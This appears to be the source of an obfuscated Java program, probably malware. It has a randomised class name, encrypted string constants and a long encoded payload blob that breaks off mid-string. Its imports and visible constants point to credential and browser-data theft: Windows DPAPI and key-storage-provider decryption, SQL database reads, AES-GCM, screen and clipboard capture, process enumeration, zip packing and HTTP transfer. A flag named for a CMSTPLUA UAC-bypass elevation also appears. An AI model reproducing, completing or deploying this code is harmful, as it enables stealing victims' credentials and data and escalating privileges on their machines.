import com.fasterxml.jackson.databind.JsonNode;
import com.fasterxml.jackson.databind.ObjectMapper;
import com.fasterxml.jackson.databind.node.ArrayNode;
import com.fasterxml.jackson.databind.node.ObjectNode;
import com.sun.jna.Function;
import com.sun.jna.Library;
import com.sun.jna.Memory;
import com.sun.jna.Native;
import com.sun.jna.NativeLibrary;
import com.sun.jna.Pointer;
import com.sun.jna.Structure;
import com.sun.jna.WString;
import com.sun.jna.platform.win32.Advapi32;
import com.sun.jna.platform.win32.Crypt32Util;
import com.sun.jna.platform.win32.Guid;
import com.sun.jna.platform.win32.Kernel32;
import com.sun.jna.platform.win32.Tlhelp32;
import com.sun.jna.platform.win32.User32;
import com.sun.jna.platform.win32.WinBase;
import com.sun.jna.platform.win32.WinDef;
import com.sun.jna.platform.win32.WinNT;
import com.sun.jna.ptr.IntByReference;
import com.sun.jna.ptr.PointerByReference;
import com.sun.jna.win32.StdCallLibrary;
import com.sun.jna.win32.W32APIOptions;
import com.sun.net.httpserver.HttpServer;
import java.awt.BorderLayout;
import java.awt.Color;
import java.awt.Component;
import java.awt.Cursor;
import java.awt.Desktop;
import java.awt.Dimension;
import java.awt.FileDialog;
import java.awt.Font;
import java.awt.Frame;
import java.awt.Graphics;
import java.awt.Graphics2D;
import java.awt.GraphicsConfiguration;
import java.awt.GraphicsDevice;
import java.awt.GraphicsEnvironment;
import java.awt.Image;
import java.awt.MouseInfo;
import java.awt.Point;
import java.awt.Rectangle;
import java.awt.RenderingHints;
import java.awt.Robot;
import java.awt.Toolkit;
import java.awt.Window;
import java.awt.datatransfer.Clipboard;
import java.awt.datatransfer.DataFlavor;
import java.awt.datatransfer.StringSelection;
import java.awt.datatransfer.Transferable;
import java.awt.event.ActionEvent;
import java.awt.event.MouseAdapter;
import java.awt.event.MouseEvent;
import java.awt.event.MouseMotionAdapter;
import java.awt.event.WindowAdapter;
import java.awt.event.WindowEvent;
import java.awt.image.BufferedImage;
import java.awt.image.RenderedImage;
import java.io.BufferedReader;
import java.io.BufferedWriter;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.IOException;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.io.PrintStream;
import java.lang.instrument.Instrumentation;
import java.lang.invoke.CallSite;
import java.lang.management.ManagementFactory;
import java.net.InetAddress;
import java.net.InetSocketAddress;
import java.net.URI;
import java.net.URLDecoder;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.ByteBuffer;
import java.nio.ByteOrder;
import java.nio.channels.FileChannel;
import java.nio.charset.Charset;
import java.nio.charset.StandardCharsets;
import java.nio.file.CopyOption;
import java.nio.file.FileVisitOption;
import java.nio.file.Files;
import java.nio.file.LinkOption;
import java.nio.file.OpenOption;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.nio.file.StandardCopyOption;
import java.nio.file.StandardOpenOption;
import java.nio.file.attribute.FileAttribute;
import java.security.Key;
import java.security.MessageDigest;
import java.sql.Connection;
import java.sql.DriverManager;
import java.sql.PreparedStatement;
import java.sql.ResultSet;
import java.sql.SQLException;
import java.text.SimpleDateFormat;
import java.time.Duration;
import java.time.Instant;
import java.time.ZoneOffset;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Base64;
import java.util.Collections;
import java.util.Date;
import java.util.HashMap;
import java.util.HashSet;
import java.util.Iterator;
import java.util.LinkedHashMap;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.Random;
import java.util.Set;
import java.util.UUID;
import java.util.concurrent.Callable;
import java.util.concurrent.ConcurrentHashMap;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.Future;
import java.util.concurrent.TimeUnit;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import java.util.stream.Stream;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;
import javax.crypto.Cipher;
import javax.crypto.Mac;
import javax.crypto.spec.GCMParameterSpec;
import javax.crypto.spec.IvParameterSpec;
import javax.crypto.spec.SecretKeySpec;
import javax.imageio.IIOImage;
import javax.imageio.ImageIO;
import javax.imageio.ImageWriteParam;
import javax.imageio.ImageWriter;
import javax.imageio.stream.ImageOutputStream;
import javax.swing.AbstractAction;
import javax.swing.BorderFactory;
import javax.swing.ImageIcon;
import javax.swing.JButton;
import javax.swing.JFrame;
import javax.swing.JLabel;
import javax.swing.JMenuItem;
import javax.swing.JPanel;
import javax.swing.JPopupMenu;
import javax.swing.JScrollPane;
import javax.swing.JTextField;
import javax.swing.JTextPane;
import javax.swing.KeyStroke;
import javax.swing.SwingUtilities;
import javax.swing.text.AttributeSet;
import javax.swing.text.BadLocationException;
import javax.swing.text.SimpleAttributeSet;
import javax.swing.text.StyleConstants;
import javax.swing.text.StyledDocument;

public class ipXbvnlzAGCN {
    private static final boolean a = false;
    private static final String a = "swap.fromMod";
    private static final String b = "swap.cmstpluaElevated";
    private static final String c = ipXbvnlzAGCN.f("NxQUGTEhExs6U1NdWH80ADNFNhM=");
    private static final String d = ipXbvnlzAGCN.f("CDh/LX8PWgo8XUJWFhY2BTdCJx5bHn8JVhg8XV4SfzExGztAPx5OFTtrYAw8UVVBRTktAz5Y");
    private static User32Lib a = null;
    private static final String e = ipXbvnlzAGCN.f("EB9VMzcqAUlyYl9eT25rX2c=");
    private static final String f = ipXbvnlzAGCN.f("EjJnXxgIflYRXWBTUjsxATU=");
    private static final int a = 0x2000000;
    private static final int b = 1;
    private static final int c = 2;
    private static final int d = 3;
    private static final int e = 4;
    private static final int f = 12;
    private static final int g = 32;
    private static final int h = 16;
    private static final int i = 32;
    private static final int j = 64;
    private static final String g = "Microsoft Software Key Storage Provider";
    private static final String h = ipXbvnlzAGCN.f("FBhbFzMuEzo3QF9fUzQ9FmM=");
    private static final String i = ipXbvnlzAGCN.f("FBhbFzMuEzo3QF9fUzQ9FmA=");
    private static final String j = "g1Js6jcHfDWZVzKniXt8x/KGc+WkVQxLwsr5Usqg+9H4AnB1yIVC1hCZpFsLoTGwGrSoEDQs+sjtxdYuv7mrfQ98oM+x6LU/mtxjssVsLyEDrSlOJne1qjz3FMU/pO3X4t3vdtSa7wzoX0fVmKqN5BvkaW9QMGwc/P9GPF3aGKI0TqEPdbp5BeqhAyhmr2wP";
    private static final String k = ipXbvnlzAGCN.f(ipXbvnlzAGCN.f("HjVcER4yRwsJY0AdcicaLgdYZwN2GR0OVkgdYXEBXjYbJx8ZCyEBMg4lC0oXenlRVSgOPRNyPB5lIid4dS9mcHVqbDUCOxRuAyZmMQoPUFYNRVtBczhoPABlPAdzGisffRVnZndxRXAJGCIVFABHRAkfcksXcWlwezgOOxMSakVxBzQ/ay8RamJhTm0cBhBmGSJDWxoxchUOcwEdZzMeKApPahtgCR0Oeh4VVnFYRjUeLjkKARtTJhd5YSobdgFifx4VOhNyPAJlIR44YRIVUGd2XmsNARh1HRBuMhgYAwwYAwRHZG4OLgZYJAR8JCsbfT8eVmMDYzAALTFSAR92Og8DCk0LAXpYfw0wKxNbPEJuMh4zZRVmdHdeYGsMXBtjGjV+OB4xahIHZGZkYicZPxRIY058GTsCeisWUWZIWTEOBz1TAjENExoTaRMFZnZ9Zg4KLgdjJDJSJGccVyseYnZbZAwMXBtjMAB2IhohUBIHcHpeczcRNwtzPBZ+CG4+dD8WZWh0YC0dXj4OBTFYFQ4hXAgXdVdwfRdoOgdpagVxQTNkdhIJc2dbTjYMGDlTMEZXJQoDCgsaA1wdczcZPBd5EkJzGQUBVTsrUHZIbzMeKQR3Fh91IxklCk0LAXlwVW47OgQSEgZmF294eywVamVmby0fFTZ1NzFHWwoDCgsaA1wdczcZPBRPakNnOG4GfSsGUHJ2d3AJXmdbHDV1IxklCk0LAXlwVW47OgdpOxxsGGdgey8RVmVYWS0JBgBkGiUBIxgfRAgNSnFFbh07CgJpakNgQxYJUEg8Z2V6Dy0dXmdWAUd6KA0IS0oTSAl3UhkrRAdpagVxQTNkdhEdRHdeYGsMXBtjHxtHWwoDCgsaSggAbjQKNwBiKwZiKBUqZC88Z2V6Dy0dXj4OAUd+FQ0cZU0RdFdwVW47OgdpagVxQTNkdhEeZGFhQS0ON2JuGiV+KhcyQAwXWldDZDM/CQd1ZwR3GQkKeBUzY3dhQTAALiEWGzFQJhgTZVYOA1dwVW47OgdpagVxQTNkdhEeZGhbRSwQFhdDNTFcIRgYRBYHc0MFfhkWCwUSEkJ8CiwEeS9vUHVhWXAPXgtSBUd6MgcxcksXemV8YQk7OgdpagVxQTNkdhEeYXZcUSgfFghzGjIEEgd4ZRUJSnFBYwlhLgdPFkB1NGcEfh47VmhLWjcQLTVQARtTFA0fXAsXdkR9Zg4JOwpnBQVxQTNkdhEeYXZcD2sMXBtmHAB6MR4ISwEXdGkFYW8WPQVyY09wGRUZVSsNUHhqdy4JFxBWATVbFAkyXAodAQFheDgKJxV1EhtlNmoddhEeYXZcD2sMXBgZNUQEJQoDCgsLXmZkczcZPBRIa0JyGmYOYygRQHZYbzEKFyVVAiZbIwsdZU0LAXlwVW47OgdiPEJsBy8ndhQsBnZcD2sMXBtjMEZXJQoDCgsZcHVAZDQaLRZpEURwGRUCVSsJdXVmbzMKGCEXBUZQJA4hXA8bW0Niex0wNQpbGgJlIjB4ZkhqdWJqdCwOBhhzCiZiNQ0ICxMMWmJddw4/KRV1JEd2GjsbeQA3ZHF2bDQKORxWAhtyPAgxXEsYRQF/eDgWDBpbIEN8MTRgYEkdZmdVd2ocKxRuGR9YMR54WxcQZFwdczcZPBRPakNgQxYJUEgdUXJxRWgJKhxWGyFyMwd4dgsYS3J7fycRDhdbEhp8MWZ6eywNVmhmWW0QJwdvBCFXJQoDCgsaA1wdVCcvWxRPakNgCWcFZC88Z2V6DhQBFRBNFh9+EQ4iQBYXdVd9UB0WCxNbJBxlIm4zZi9mVHdmAjAaAWN5MhtcMh4xXEwOdGlUbm4NPgJiGR1uJBkEYygNc2V2WSUOBz1QARtiRAUTChULS3Zxfw1tKhBpakVwJjQgfDseYXZcDiwQPCFjGD8EJQoDCgsaA1wdczMWCwViJARgCQkCYysRUHIBD20dFSFVCyJQMgoyAykdWEh0Zh4ZDhRbPFhXGAoxaS8zUWVYdykQJz1oEDJQAAx6ZQsaA1wdczcZPBRLClxgQzAKeTtqU3Z2d2cdGAdLFh9yNgcxdkEecWVifB0SOB9bEhtmCCgzYRISUHZbBmYfFjZ1AyFQER0ffhccen4dczcZPBRPakNgCR0OeQ4VdXhcDmcPBzEWCyJXEw4fXE8TdgFifCcSDhBiKxtiFxp9ZiwJdWVKY2ofOxxYHjZiFB4IRxMOcF9GYW8aKBVPakJsQywqZC88Z2V6Dm0dFz0KARt6ERklUEANXHpTYQk7OgdpagVxQTNkYj8JdWFLBm0MFSp0Aw9HIDolCgsaA1tbeRpoJQJlJER1IxkdUAENa3ZmAmo7BwdbCUd6KA0JQEwYSH1wVDM7DAV5akVwJjQgfDseYXZcDmYeFTZiGRB6IhAsSxMaYABFYwoOCQdbFgRlJB0EfQ5rU3VhDmgOBzEWMCFcEgghRw4cSAFxfDcoPRpIJxthMSx9ZkkNalNIe2YZBTZxGUYMJBgfWEwKWmEEcA0zDRVlJER1IwUOYygRWHdmcykALmdZCxsNIgkxfjUYSAFmezcaPQpLJBliGDg/dBE0Y3gAZAwMXBtjMA9+PRkfRFINSkdkbw0/PgVLEkBwGQUCYzs0U3FYWTEALTUWFB9fIRd5YSoaX1tAex0wDhNYJwViMig5aRVmaGVIcGsNARhgGjYBERp4ChMYXlxbch0aJQJpakNgQxUdeihrZ3MDYC0dXj4OFh91IxkhREoeYXZkVSgKNxNLCkBmQTMidhEWU2FmWWkQFRxiHDNmEx0fdh4JSnFBYwlhLgdGEkJ8CRYbeg4Vend6VQ45KWcVMQ9MOgx4fkAKX0hTZjQoGR52AgNsMSt4axUJdXZYTmsaBSVjHRtYKAgfeRUORUdBYTcwNxVlJDNwMWcCfxAwVmh2fDYQPWoTCzFlEQh5eRQeXwBieDhhKhpYY1hlNQUzZRUJZ2ZLWW8fXWJxHTV+MRUPch4JWlQZcihpKgV1Ck9gQhYCVSsVf3F2d2oKGCJZBRtiJQkyXEkYAUh1eDgWCBpbAgJsJhl5djgsBnZcD2sMXBtjMEZQKBcxdk0NA1tGYG8WJwVIJ0NhHhUKeTsFVnJ6DioLFyUZAUdmKDkKSw4XdnZmeTg8LgV2ATVxQTNkdhEeYXZcDi4bBgh0GiVfJR4hXE0NWmVAczQgIBRLFgN1CmsqZC88Z2V6Dm0dFz0KARt6ERklUEANXHpTYQk7OgdpagVxQTNkYj8JdWFLBm0MFSp0Aw9HIDolCgsaA1tbeRpoJQJlJER1IxkdUA4JYHFhWSoJLmMOFw92JA0Yaksbenl4ZjcSLhVlEgF8QTQ6Yj8oV3ZYVWYcBQhkGiZlKQoPQAgNSlgAczhoIhRIASRgQxYJUA4RdXNqDigXOT4OFh91IxklCk0YW3J8VW83OhpLPE9xCSgFVRE3emJ2eCcOKTVjMEZXJQoDCgsaSl9FbhoWKBRLEhhzCisEYygOZ2RqDigXOT4OFh91IxklCk0LAXlwVSg8KBpYIBxhMgYxcDsdemJ2eG0QFhBuGQ9cKBcxfRcQZFwdczcZPBRPakNgQxYJUAFmUHFLRTMNBwMXEDV2OA0PfUsdSAFhfG4rRAdpagVxQTNkdhEeYXZcD2sQFRx3HEcEJR0YAxcXY1sZZDMwDARbGk5lQTgJUEg8Z2V6Dy0dXj4OFh92FgoyQA4edmlQVScoPRBlMBxiQQkddhEeYXZcD2sMXBtjMEZXJRgPXAgJSkdGZw43PAZ3BUNgQxYJUEg8Z2V6Dy0dXj4OFh91IxkJB04bdlRhfxkoXBpbFlhlIgYxe0oZV2dYdykJB2N1HB92FBclAgEaA0QDcx0vWxRPakNgQxYJUEg8Z2V6Dy0MAwR3Fh91IxklCk0LAXpRVxdoRAdpagVxQTNkdhEdUGV6DygfBhBvNSZmIhoYAxYIA3IdbgoaKApbEkV8OCcZfh4RUWV6ZG0dGCVVCx8BMgoxBwgbdl9TYQk7OgdpagVxQTNkZT9mc3ZcVWgZKypyGUZQFhkYaQsIWlQdYTMOOwdLPAZ8OCwJYzg7c3dmdzMJKTESBUZyJwoyAwsRdlx3fTY3OgZ5ax1iGDh8ZUkVcFJmZ2YeCGpABCFXJQoDCgsaA1wdYwlhDAByJ0N8JDsaUEkwZ3dxRXAJGCJZAjFiNA4xXAsYAUB9fygWCxpbFkNzGxUddhEeYXZcD2sMXBhoHSFXExkPB1YKXnIdZxkOKxViNAZ2GQUOVgERZHJ2AzYbJxwOFh91IxklCk0LS3J3fzM0PRpLJx1zGxUdfDseYXZcD2sMXBtjGiV+MR0YAxUaSlMEZA0aBgBlEkZ2GRkOVkhmdXZhQTQAGGoXGx92MQoxZkAbcWl7VW83JAdiATVxQTNkdhEeYXZcD2sMXBtjGiV+NgchchUYA0NGYG8WLAV1FgV3Hh4FUA4JYHEBD20cOTlKHDV1IxklCk0LAXlwVW47OgdpagVxQTQxZUkOYWVYAiwcARtCMEZhJwx6ZQsaA1wdczcZPBRPakNgQxYJUEg8Z3FYWWsQPQtZFB9+JwkyQEwLagRwex1hLRpLAQVwGztkZRUZdWYBDyUNARhiHAB+ERh4aQ4QZFwdczcZPBRPakNgQxYJUEg8Z2V6DmoOCCJZCyEAERkPXEscAXF8VW5gCwdmGUZxByx9Yi9mV2F2RigbFRx3HhsAFAx6ZQsaA1wdczcZPBRPakNgQxUoVhIoGWV6Dy0dXj4OFh91IxklCk0XZlRjUA0wDgVpYwJlISw8YjsWV3ZYWS4QNxtCMSFQNxkfZgwKcwEBYG8SLhoSCR1uKBYJUEg8Z2V6Dy0dXj4OFhx+KA14dgscW2oDeTcoPRpYPFhzQDc9ch4ecXdcDygKARtCMSFQIDolCgsaA1wdczcZPBRPakNgQxYJUEg7dXZhAzMOFyVSARx+FAt4VwEJdFdwVW47OgdpagVxQTNkdhEeYXZcD2sQOzZtHR9mMQgPdgwNdFtTZxoSCwBpN0FkJDsaeREVenJ6DnAPBwMXCyJiNxkDaQEJdFdwVW47OgdpagVxQTNkdhEdYngAZAwMXBtjMEZXJQoDC0sYWXpkczcZPBRIGUNwNBEdfjtnZ2d2RjYdGBh3Fh91IxklCk0LAXpmeDgWLRNLFQVtByw8a0gzcGUBcy4bBTpkHjZ5ExkTaQ4QZFwdczcaPwJiGR1uJBkEYygNc2VwUSoKFRNXFhAEIwkyRBEeZnVwU25sOgZ2FQVnOBFkdhEeYWFbBjcMFjlTMEZXJQoDCgsaA1sZZAkeDQNPawZ3GREefR4Nc2d6BhI8BmMYGx9+EQ4iQBYXdVd9UB4aKxASFhpnGCglYRUJc2d2Am8aBhtxHjVcKgcyAwgNdERIczQrWxRPakNgQxYJUEg8Z2V6Dy0dOz1WCzJmKAgIR0gQS0RgeDMNIAdpYwZlBzQxZEgRZmFYb2wZN2NtGjVcEQonZQsaA1wdczcZPBRIGUdgCDcyez00U3FLRWoPBzEVBEZuPBciYhUNXENTYQk7OgdpagVxQTNkYj8JdWFLBm0MXBBXAzVYIgomYTsaA1wdczRoPAR1ZwRwNDAJeDFvZ2V6Dy0dXj4OFhx+KA4iXAgeanl2fg0wDhR5YgB7JjNkdhEdYmBxfDUCOxRuAyZmMQoPUBIHcHkEZx0ZPxRLZwVyGicIUEhmanhIc3AOBzFTGx92NwgfYkAeagRwezcKNxpYPBtmQR1kdw5rYWRkYGsMXBtjGQBiPgoIYTsaA1wdczcZPBRPa0B1NCcYeUg7VnF6D20dFzVOBkZYNxkjVEAYSkRgU25sPzdPagVxQTNkdhEeYWZmd20QLAtjHhByJh0PB0wFVUNIczhoPARbJEB1MzsbeUgzZHJYAnANCCZ3Fh91IxklCk0LAXlwVW47OgYSawVjB285YhISe3dqd2gbFSVxHQ8BOBoxckwJSldEZzdtPQV1GURwGQ0KeQEFdXEBdCkLLTUZBiENOAgIR0sdWGpRUBkWPxd1JBhsMSgzYRFqZmF2AiwcBhBCMTZmFBwhQ0seWVxGdDMZWxRPakNgQxYJUEg8Z2V6Dy0bOTkOBBxmNw0iSxAOegFxeCczDhRlCkNhMgY/ZRUZcWJcc2gZK2puHR9EJxkfRxIKVQgZZDMeLgB5ERhlIxUbfTs8YlVcDy0dXj4OFh91IwkfcksXcWlwfycCIRplEgZiQTMidhIsY2VIf2kbBQhyMCIFBjolCgsaA1wdczcZPBRPakNgCTQ5UEg8Z2V6Dy0dXj4OFh91IxklCk0LSGJ9Zh4WPRNMBQVnOBFkdhEeYXZcD2sMXBtjMEZXJQoDCgsaA1wdczQKNwZIJx5gQx0BfR4JVHZhTi0PLSVZBRtYEwp4CxEbWFx7fx0CDhV5aw5hFzQ4ZEhrYWZ2RmscKzZ1HTVTJRIPegANSnVEZxk0KgRYIE5gQzt7cRNqRWZqBzEXOT4OFh91IxklCk0LAXlwVW47Ogdpa0V8QxFkdhEeYXZcD2sMXBtjMEZXJQoDCgsKcGlIbgoRJhRMaxBiHSwSUhJrfGh0YC0dXj4OFh91IxklCk0LAXlwVW47OhRLCgJsCG84cDsdQmB6D2sMXBtjMEZXJQoDCgsaA1wdczcZPBRPakNyOBUbfhEvYGNcDi0cXxxUEiZXMx15SwgJAHlhbwoRKwN2ak52QC8/cDgadXFlAzcAXQt0ChxtNA55aU4ed3JcdCgNIhRPIB1wGhkIYzgVU3J6c3QJLSVVCzFyFgoyeU0OXHl0fR1tKhZ1ahlxB2dgaxIJanR6DmsVFRgYHg5AJQkIYlYHcHkEbhppGgRGHkN5ChUJVUg7VnhYezYAPSpNFhtuJAgiREALSwh8YQk7OgdpagVxQTNkdhEeYXZcD2sMXBtjMEZXJRx4CxUKWmEEdR0ZPhFMBQdsNwoZahIOdWIAWmgaBBBVESZTNB0cBggJZX1kbBoBIQNmJ1x1Gyc5ch40cHIAXjcOAhtHMA9+KhofahcaZGYdZBkeCgNbIx5gChVyfkgRYnVmQTAALiVZAR8BKAgxBwEeSwkLeyc7NgdlChtsCB4zZQ4wYWFbBisbARhCNUQEJQoDCgsaA1wdczcZPBRPakNgQxYJUEg8Z2VxZC0APTVYBQBbIxkMfRAHX3Vlb28BJwNMO1x2NTcmcA4KeXQAQisPODVwCUd1NgwcClYdWVhBdA4/JxZMPxhsJxIfUS87U3Jmfy8OCCYYGx92NQkxfg0cX1dweyYsOgRiAgZhMjA8YUhqdXdxDigZKypkMABAOQoDAz8HcFMEcxppGgRLakdgCisbYwFqU3ZlYC0KGCFQBQ92IBgnZU0LAXlwVW47OgdpagVxQTNkdhEeYXZcD2sMFjljAyVuKhkcZQsaZ2ZedDgdKBN2Ox91Cm4IfDxvdGJ1XmkbBD5QERBTNx4cAg0IX1NjbwoJKwZPaxpiIjdyexEdd2ZIeysbAjVjHg5AJQkIYggKcF9FZG5tKBVlGlxwF24OYysFZXh2WSkdXwgOFjJYKA0TAk0Janl2Zg0/OBZwHgVhQQlkZEhqV2hIc2YONxh3GiZ+IgoIeRcQZFwdczcZPBRPakNgQxYJUEg8Z2V6DggQXBwOFh91IxklCk0LAXlwVW47OgdpagVmCBo6a0gVUWZIb28ONxhAMAB+NxcMZQsKVQgZZDMeLgtYY0dgCWcFZC88Z2V6Dy0dXj4OFh91IxkieUkFanlwVW47OgdpagVxQTNkdhIsBnZcD2sMXBtjMEZXJQoDCgsaA1wdczMWCwVLEgZiKBYZeElrfGNlbCYQXBwOFh91IxklCk0LAXlwVW47OgdpagVmCB45axUKe3ZcBggbBgdjFh9mMRgfchUaZGZkczcZPBRPakNgQxYJUEg8Z2V6Dy0dF2IXAiF6MQcyCwodWAFiVwk8Oh5lagFnMjA8azwNamdxRTMVFRhjNUQEJQoDCgsaA1wdczcZPBRPaxtuKBYJUEg8Z2V6Dy06CABKHDV1IxklCk0LAXlwezgaORVyJwVlIig+YUgJcGFcUmkIF2NYEUZhKQoJRDw5ZghlUg1tKQdbYwB1NG4AVUg7YlVcDy0dXj4OFh91IxklCk0LAXJbZh00LhR1Flh8GW8mYhUKY3R6D2kcBhhzAw8BKBoYQBAHcFRFYRoWCwVpYiRgQxYJUEg8Z2V6Dm0QXjl3Ci8NSBgIRAoXZkRieB1tPBF5MEBhFx4xay8ZZXgBbDUCNxtjMEZQOgoPRAgNSl8BczcwNxoSax1uKBYJUEg7eFVbfCgXPT1WCzJ6NxkhWEAYSHZ4VW83OhdyJA5sIi9kdBUJUWVbDmwaBSp3NUZQExkfBw8JVUNBcScZPxFpax1uKBYJUEg7c3FbbC0LJxwOFh91IxklCk0LSHZ9Zg4KLgdiYwJlMTQ8azwRanZffGscBgRgHBB5JR4hXE8NWkdBZDc/PjFzPDpgKGsJdj03BH5abxIQOzVxNg91KhkhXEscS3p9eTc0Lgppax1iGDh8ZUkVcHgAZAwMXBtjMEZXJQoDC0wJVQBDZxlsPDRgJC99KCcZfh4JenZqVWoOCD1XCyEBMgp4CxIaAXl2fR43OAV2ATVxQTNkdhJvYWZmAiwcKz1jNg99FAoIYTsaA1wdczcZPBRPawZ3GQUeeis0Z3NLfCgXOT4OFh92IA8IeRMFZnZ9Zg4KLgdlOAJmCDB4UEgRYGdhWW0fXBtCMA9uOBwfdhYaRQBFYQkODBRMGRpgChEcfhFqc2V2XSoKFz0SFB99IRglCxMFanlwVW47OB9yPFhjCAY/ZEkvZmFYb2wZNxNDMAB6EhgxXBUQY2IAdQsoPQV1FgVzQxUgYxEFVnhzDi4JLj1tCyFAKAgDChULSH5hfTc0NwdpMAJsGDh5axEoYWJYAi0QLARuGiV5KQoIQBIIcEdKfjcaOwRyIA91NCgCUEkweWVxZB0dXj4OFhxmMQt4CxMFanlwVW47OgdpagVjGGZkdBEZdWdmZ2YZNyFjGiV+MR0YAxUcen4dczcZPBRPakNgChkEYygNc2V2AjANLQtQCzJlIxx4C0wYdn57fG48PBRyIBhjCjhzZi9memdxQigfFWNqHR9fFAx6ZQsaA1wdczcZPBRLClxgQzAKfhENanhLWTMKXhAOAjFiNw4yA0sJdFdwVW47OgdpagVxCBo8ay8ramJ6VWsLFj5gHjZ6FBcxdksaRWYdcDQsLARYJAVzNG4ffQ4vZ2h6DnAALRsXCzVDIwkxRE4ecVRifG5sDhdbZ1hhMhl4dBE0YXMAcGseJxhCNhxDWwoDCgsaRWIdYwkeKAR1N0NmCjwCUA4oGWV6Dy0dGAB3Bw1EIggfdgsYAXpYezcKCRByaz5sMm99Yi4FUGVLUWYbXBtCMA9uOBwfdhYaA3UKbgkKNwB5HUNzCm4AfRE0VmV1fG4dGBh3Fh91IxkiQAgZXHpTYQk7OgdpagVxQTNkZEgGYXhcAiwZKz5kAyEAJR4hXFYNVUNKdQs3PBRPakNgQxYJUAENUHhbQXAdFzUZBiENOAgIR00KXHpzfB0CCxBpawNiF29zZBcZYGZmdysZPAtrGQ9cFhkfdRAcen4dczcZPBRPakNgCisDUEhnZHVmQTAALiVZAR9fIw0PXAoYW3JiVxdoOgdpagVxQTNkdhURVmdxQSwMFQBoAwB6Ih4hXA88cGkFYG8VPBESagBwNG4NfR4OZ3RxeC05LAATGzFuEggiQEAXal94ex0wPhR5CQVwGztkYC0wYXZcD2sMXBtjMEZXJQoDC0wJVQBDZxlsPAR1Ek93HhYDVy87anhIRSoQPT1WCzJ6OAgxXEELAAhRVDM8PBd1HkNiGxUddhEeYXZcD2sMXBhCNhxDWwoDCgsaA1wdczcaCgdYJ0N1GjsYejsFZnZqD20dXiYYECNbIxklCk0LAXlwVSceDRNPah1sCCg5dhURVmVYRmsZKwNjHSUBKR0PXEwJWgBRbgkKNwB5CUNyNjgJUEg8Z2V6Dy0dXj4OFh92EgoDCg4bdgF0eDM7PARPaxhsMm99ez8RVmVYRicMFjlTMEZXJQoDCgsaA1wdczcZPBRPakNgCmYOejgNZHZIRi0fKgAOBiENJwp4dk4edmp3UA4KLRdIJFhlJhk9exEedXgBDyUMXBNsMCFXFgoPRBIJSkhKYwlhOAcSFgVzGh0YeQ4KUWJ6bC0fKT4YMRpMBT4hdU8JdFdwVW47OgdpagVxQTNkdhEdYmB6D2sMXBtjMEZXJRsdZQsaA1wdczcZPBRLMER1NDMOei9maHZhQWsNB2YXGx92NwgfYkAeagRwezcKNxpYPBtmQR0zZi8ZdWZmUigKXCFjMRxfJRx4C0sYWXpkczcZPBRIGUNwNBEdfjtnZ2d2RjYdGBh3Fh91IxkieSoaXlhxZh00JxBpaxVhFzA4YS9mc2VaQSgcBSpmHR95JQsTCwgOc3FKYw0ZDgVlPAFkChEYejgdUHFYQjEdFwtbBRp2JA0YRA8ecXJ0UG48LhpbAgJsJh1kdw5rYWRkYGsMXBtjGQBiPgoIYTsaA1wdczcZPBRPaw93KBYBUB4RUHdIWTMfAzlVBUdmOA0PdRMFanlwVW47OgdpagVhMgYzYiwOYWZIQWgZLDZxGUZXOgoPB0EKWnFAczMCNwNLJAB4GhkIYzgVU3J6VXAALRsXCzVfOg8DCk0LAXlwVW47OhV1PwVzQThgZi8RVmFIcywKARh1HRB6Mh4hdQ4QZFwdczcZPBRPakN2Cm4EfDsVdWd2DhoAF2MOAhtyMg0YVEoXZmlQVW4WPxpbHgFtCDg4Yiw7VmJ2RTMMFmZjGyV+NAoICwgOc19dbgoSOBZpak9yNCcOeTo7ZHFLQWcALiEWB0Z1FRkiQEoddlRiUG48ORdbJBxmGDw5dAFqYGZLRWgaXD1rNhtXOgslCw4aRWIAdQs3PBRPakNxHhUIfh4Rand6DzUOAxAOACNbIxklCk0aXlhRYQ0sPRBpawJsGDh5axEeYnZcB2kOKTpvHRB5JR4PB00OcwRFZxkJPBESakFgJzQ5YwEVc2V2bzMPCGITBkdmEggfdhsbWAV8eDcVOgZ5awNhGAo4ZQ4sBmZmd20QLAtjHjZiIhoYQAwFcHFKYDNhKRRMGUNmQywJURI0Z3MDYC0dXj4OARx+PBkiYSoLAXlwVW47OgdpaxhsMjw4YREddGhIc2cZLARyMEdbJRIiAxINc18EZxg8DQVlIERzOCcMfR4RA3h2ezwPBzEWCyJQMhclaRMFanlwVW47OgdpagVjGGZkdBI7UGd2RWwfLBdxAw9+ERkyQBMaAmJbcicZLBoSax1uKBYJUEg8Z2V6Dy0dXj4OFhx6KA4sQAEeWFR9fDgVDBdYYwJhF299aS8zUWVYdykJXBtwCkdXNQgcYTsaA1wdczcZPBRPakNgQxYJeisVc3JhBjMbJxwOFh91IxklCk0LSwhAVW47OgdpagVxQTQyZkgzUWlmb20bFWN2MEdbJR0xahUJSmldZwgrLDMTASRgQxYJUEg8Z2V6DjYOOT4SFkYFJAcxdikdWEh0Zh4ZOhZiHQVxGA5gZEhqXmhIc2cZLAdxGTV+JxIxchUNSkdKZDQVDRRIASRgQxYJUEg8Z2V6Dy0dXj4OAiFiNwYhakgcWAFnfG5hNxNLPAZmCCgCZEhqZWdhXm8MXR9zCkdXFAx6ZQsaA1wdczcZPBRPakNgQxUffR4RcHFYcCgXOT4OFh91IxklCk0aXldwVW47OgdpagVxB28/YAEdeGB6D2sMXBtjMEZXJQoDCgsaSmEZYW5tAwpbFk91MwobeTsVZX1IdzMKFyVZARx5EwohXE8YWGZ1eDgNDhdyIFhhGDB4dBE8dnd1TnAKAjlTMEZXJQoDCgsaA1tbczMWOwNLJABgQy8OVhU7YlVcDy0dXj4OFh91IxklCk0LS3Z3fCYWCxp1PBxmF254ZiwVamZLRWYXKyZxHQ9cNAcDCk8eAlxEcSgrWxRPakNgQxYJUEg8Z2V6Dy0JPSVTAUd+ExsdZU0LAXlwVW47OgdiGTVxQTNkdhEeYXZcDm4cBSZxETUBERkPckEXYwQEYxcWCwViIE51IwUYVSsRYHVbWSwOLSVVGzENExclVEgcW3ZhezcaPQQSHQVhFzAmaz8SYXhVdG8MFWtkGQ8